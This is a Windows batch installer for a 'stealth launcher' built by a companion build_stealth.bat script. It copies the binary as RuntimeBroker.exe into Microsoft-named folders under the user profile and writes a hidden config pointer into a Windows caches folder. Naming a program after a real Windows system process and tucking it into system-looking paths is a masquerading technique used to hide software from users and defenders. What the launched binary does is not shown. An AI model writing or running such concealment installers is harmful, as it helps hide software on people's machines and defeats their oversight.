@echo off
setlocal EnableExtensions
cd /d "%~dp0"
if not defined USERPROFILE goto :noenv
set "LOCALAPPDATA_F=%LOCALAPPDATA%"
if not defined LOCALAPPDATA_F set "LOCALAPPDATA_F=%USERPROFILE%\AppData\Local"
set "APPDATA_F=%APPDATA%"
if not defined APPDATA_F set "APPDATA_F=%USERPROFILE%\AppData\Roaming"
set "REPO=%~dp0.."
set "DIST=%~dp0dist\RuntimeBroker.exe"
set "INSTALL_DIR=%LOCALAPPDATA_F%\Microsoft\Windows\RuntimeBroker"
set "INSTALLED=%INSTALL_DIR%\RuntimeBroker.exe"
set "CACHE=%APPDATA_F%\Microsoft\Windows\Caches"
set "DATAFB=%LOCALAPPDATA_F%\Microsoft\Windows\RuntimeBroker\data"
if not exist "%DIST%" (
    echo Build first with build_stealth.bat
    pause
    exit /b 1
)
if not exist "%INSTALL_DIR%" mkdir "%INSTALL_DIR%" >nul 2>&1
copy /Y "%DIST%" "%INSTALLED%" >nul
if errorlevel 1 (
    echo Install failed: copy error while writing %INSTALLED%
    pause
    exit /b 1
)
if not exist "%INSTALLED%" (
    echo Install failed: %INSTALLED% was not created
    pause
    exit /b 1
)
if not exist "%CACHE%" mkdir "%CACHE%" >nul 2>&1
2>nul > "%CACHE%\config_source.txt" echo %REPO%\config.json
if errorlevel 1 (
    if not exist "%DATAFB%" mkdir "%DATAFB%" >nul 2>&1
    2>nul > "%DATAFB%\config_source.txt" echo %REPO%\config.json
)
echo Installed stealth launcher to: %INSTALLED%
echo (User-profile folder only; nothing in System32 or system folders is touched.)
pause
exit /b 0

:noenv
echo ERROR: USERPROFILE is not defined; refusing to guess install paths.
pause
exit /b 1
